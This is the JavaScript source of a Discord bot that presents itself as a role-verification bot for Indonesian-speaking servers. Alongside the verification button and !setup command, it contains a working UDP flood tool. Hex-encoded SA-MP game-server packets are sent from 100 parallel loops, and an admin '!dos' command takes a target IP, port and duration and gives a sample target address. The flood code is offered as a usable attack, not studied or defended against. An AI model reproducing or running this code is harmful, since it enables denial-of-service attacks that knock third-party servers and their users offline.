const fs = require('fs');
const path = require('path');
const http = require('http');
const dgram = require('dgram');
const {
  Client, Events, GatewayIntentBits, ActivityType, PermissionFlagsBits, MessageFlags,
  ActionRowBuilder, ButtonBuilder, ButtonStyle, EmbedBuilder,
} = require('discord.js');

try { process.loadEnvFile(path.join(__dirname, '.env')); } catch {}

const TOKEN = process.env.TOKEN;
const PORT = Number(process.env.PORT || 8000);
const CONFIG_FILE = path.join(__dirname, 'config.json');
const HIJAU = 0x2ecc71;
const MERAH = 0xe74c3c;

const loadConfig = () =>
  fs.existsSync(CONFIG_FILE) ? JSON.parse(fs.readFileSync(CONFIG_FILE, 'utf8')) : {};
const saveConfig = (data) => fs.writeFileSync(CONFIG_FILE, JSON.stringify(data, null, 2));
const embed = (teks, warna) => new EmbedBuilder().setDescription(teks).setColor(warna);

// ============ DDoS PAYLOADS (dari ddos.py) ============
const Pacotes = [
  Buffer.from('53414d5090d91d4d611e700a465b00', 'hex'), // p
  Buffer.from('53414d509538e1a9611e63', 'hex'),         // c
  Buffer.from('53414d509538e1a9611e69', 'hex'),         // i
  Buffer.from('53414d509538e1a9611e72', 'hex'),         // r
  Buffer.from('081e62da', 'hex'),                       // cookie 7796
  Buffer.from('081e77da', 'hex'),                       // cookie 7777
  Buffer.from('081e4dda', 'hex'),                       // cookie 7771
  Buffer.from('021efd40', 'hex'),                       // cookie 7784
  Buffer.from('021efd40', 'hex'),                       // cookie 1111
  Buffer.from('081e7eda', 'hex'),                       // cookie 1111 alt
];

// ============ DDoS LOGIC ============
let dosRunning = false;
let dosStats = { sent: 0, errors: 0 };

function startDos(ip, port, duration, onFinish) {
  if (dosRunning) return null;
  dosRunning = true;
  dosStats = { sent: 0, errors: 0 };
  const startTime = Date.now();
  const endTime = startTime + duration * 1000;
  const threadCount = 100;
  const threads = [];

  for (let i = 0; i < threadCount; i++) {
    threads.push(new Promise((resolve) => {
      const loop = () => {
        if (!dosRunning || Date.now() >= endTime) return resolve();
        try {
          const sock = dgram.createSocket('udp4');
          const msg = Pacotes[Math.floor(Math.random() * 3)];
          sock.send(msg, port, ip, (err) => {
            if (err) dosStats.errors++;
            else dosStats.sent++;
            sock.close();
          });

          const p = Number(port);
          if (p === 7777) {
            const s2 = dgram.createSocket('udp4');
            s2.send(Pacotes[5], p, ip, () => s2.close());
          } else if (p === 7796) {
            const s2 = dgram.createSocket('udp4');
            s2.send(Pacotes[4], p, ip, () => s2.close());
          } else if (p === 7771) {
            const s2 = dgram.createSocket('udp4');
            s2.send(Pacotes[6], p, ip, () => s2.close());
          } else if (p === 7784) {
            const s2 = dgram.createSocket('udp4');
            s2.send(Pacotes[7], p, ip, () => s2.close());
          } else if (p === 1111) {
            const s2 = dgram.createSocket('udp4');
            s2.send(Pacotes[9], p, ip, () => s2.close());
          }
        } catch (e) {
          dosStats.errors++;
        }
        setImmediate(loop);
      };
      loop();
    }));
  }

  Promise.all(threads).then(() => {
    dosRunning = false;
    if (onFinish) onFinish(dosStats);
  });

  return { startTime, endTime };
}

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMembers,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent,
  ],
});

client.once(Events.ClientReady, (c) => {
  console.log(`Logged in as ${c.user.tag} (ID: ${c.user.id})`);
  console.log(`Connected to ${c.guilds.cache.size} server(s)`);
  c.user.setActivity('verifikasi Role ', { type: ActivityType.Playing });
});

// Tombol verifikasi
client.on(Events.InteractionCreate, async (i) => {
  if (!i.isButton() || i.customId !== 'verify_button' || !i.inGuild()) return;
  try {
    await i.deferReply({ flags: MessageFlags.Ephemeral });
    const { guild, member } = i;
    const dm = async (e) => {
      try {
        await member.send({ embeds: [e] });
        await i.deleteReply();
      } catch {
        await i.editReply({ embeds: [e] });
      }
    };

    const roleId = loadConfig()[guild.id];
    if (!roleId) return await dm(embed('❌ Role verifikasi belum diatur. Minta admin Untuk men set up Role`.', MERAH));

    const role = guild.roles.cache.get(roleId);
    if (!role) return await dm(embed('❌ Role tidak ditemukan di server. Minta admin jalankan `!setup @role` ulang.', MERAH));

    if (member.roles.cache.has(role.id)) return await dm(embed('✅ Kamu sudah MENDAPATKAN ROLE', HIJAU));

    try {
      await member.roles.add(role, 'Verifikasi tombol');
    } catch {
      return await dm(embed('❌ Bot tidak punya izin untuk memberikan role. Pastikan posisi role bot lebih tinggi dari role yang dituju.', MERAH));
    }

    const berhasil = embed(
      `Halo ${member}, kamu berhasil diverifikasi di **${guild.name}**!\n\nRole **${role.name}** telah diberikan. Selamat bergabung! 🎉`,
      HIJAU,
    ).setTitle('✅ Verifikasi Berhasil!').setFooter({ text: guild.name });
    if (guild.icon) berhasil.setThumbnail(guild.iconURL());
    await dm(berhasil);
    console.log(`Verified: ${member.user.tag} (${member.id}) → ${role.name} (${role.id})`);
  } catch (err) {
    console.error('Gagal verifikasi:', err);
  }
});

// Perintah !setup @role
client.on(Events.MessageCreate, async (msg) => {
  if (msg.author.bot || !msg.guild) return;
  const [perintah, ...sisa] = msg.content.trim().split(/\s+/);

  // ============ !dos [ip] [port] [waktu] ============
  if (perintah === '!dos') {
    try {
      if (!msg.member.permissions.has(PermissionFlagsBits.Administrator)) {
        return msg.reply('❌ Kamu tidak punya izin untuk perintah ini.');
      }

      if (dosRunning) {
        return msg.reply('⚠️ DDoS sedang berjalan. Tunggu selesai dulu.');
      }

      const [ip, portStr, waktuStr] = sisa;
      const port = Number(portStr);
      const waktu = Number(waktuStr);

      if (!ip || !portStr || !waktuStr) {
        return msg.reply('❌ Cara pakai: `!dos [ip] [port] [waktu_detik]`\nContoh: `!dos 64.235.37.34 7003 30`');
      }

      if (isNaN(port) || port < 1 || port > 65535) {
        return msg.reply('❌ Port harus 1-65535.');
      }

      if (isNaN(waktu) || waktu < 1 || waktu > 300) {
        return msg.reply('❌ Waktu harus 1-300 detik.');
      }

      const statusMsg = await msg.reply(`🚀 DDoS dimulai!\n🎯 Target: \`${ip}:${port}\`\n⏱️ Waktu: ${waktu} detik\n👥 Threads: 100`);

      startDos(ip, port, waktu, (stats) => {
        const durasi = ((Date.now() - startDosStart) / 1000).toFixed(1);
        statusMsg.edit(
          `✅ DDoS selesai!\n` +
          `🎯 Target: \`${ip}:${port}\`\n` +
          `📤 Total sent: ${stats.sent}\n` +
          `⚠️ Errors: ${stats.errors}\n` +
          `⏱️ Durasi: ${durasi}s`
        ).catch(() => {});
      });

      const startDosStart = Date.now();
    } catch (err) {
      console.error(err);
      msg.reply(`❌ Error: ${err.message}`).catch(() => {});
    }
    return;
  }

  // ============ !setup @role ============
  if (perintah !== '!setup') return;

  const balas = async (teks, detik) => {
    const kirim = await msg.channel.send(teks);
    setTimeout(() => kirim.delete().catch(() => {}), detik * 1000);
  };

  try {
    if (!msg.member.permissions.has(PermissionFlagsBits.Administrator)) {
      return await balas('❌ Kamu tidak punya izin untuk perintah ini.', 5);
    }
    const teks = sisa.join(' ');
    if (!teks) return await balas('❌ Cara pakai: `!setup @role` — mention role yang ingin diberikan saat verifikasi.', 8);

    const id = teks.match(/^(?:<@&)?(\d{17,20})>?$/)?.[1];
    const role = id ? msg.guild.roles.cache.get(id) : msg.guild.roles.cache.find((r) => r.name === teks);
    if (!role) return await balas('❌ Role tidak ditemukan. Pastikan kamu mention rolenya langsung, contoh: `!setup @Member`', 8);

    const config = loadConfig();
    config[msg.guild.id] = role.id;
    saveConfig(config);

    const panel = embed(
      `Selamat datang di **${msg.guild.name}**!\n\nTekan tombol di bawah untuk memverifikasi diri kamu dan akan MENDAPATKAN ROLE`,
      HIJAU,
    ).setTitle('🔒 Verifikasi ROLE').setFooter({ text: `${msg.guild.name} • Sistem Verifikasi ©SANZZLUA` });
    if (msg.guild.icon) panel.setThumbnail(msg.guild.iconURL());

    const tombol = new ActionRowBuilder().addComponents(
      new ButtonBuilder().setCustomId('verify_button').setLabel('✅ Verifikasi').setStyle(ButtonStyle.Success),
    );

    await msg.delete().catch(() => console.log('Tidak bisa hapus pesan (butuh izin Manage Messages)'));
    await msg.channel.send({ embeds: [panel], components: [tombol] });
  } catch (err) {
    console.error(err);
    await balas(`❌ Terjadi kesalahan: ${err.message}`, 8).catch(() => {});
  }
});

// Health server (sama seperti versi Python)
http.createServer((req, res) => {
  const ok = req.url === '/' || req.url === '/healthz';
  res.writeHead(ok ? 200 : 404);
  res.end(ok ? 'OK' : 'Not found');
}).listen(PORT, () => console.log(`Health server running on port ${PORT}`));

client.login(TOKEN);
